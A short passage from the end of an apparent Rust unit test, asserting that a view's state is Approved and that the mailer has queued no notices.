    assert_eq!(view.state, State::Approved);
    assert!(world.mailer.notices.lock().unwrap().is_empty());
}
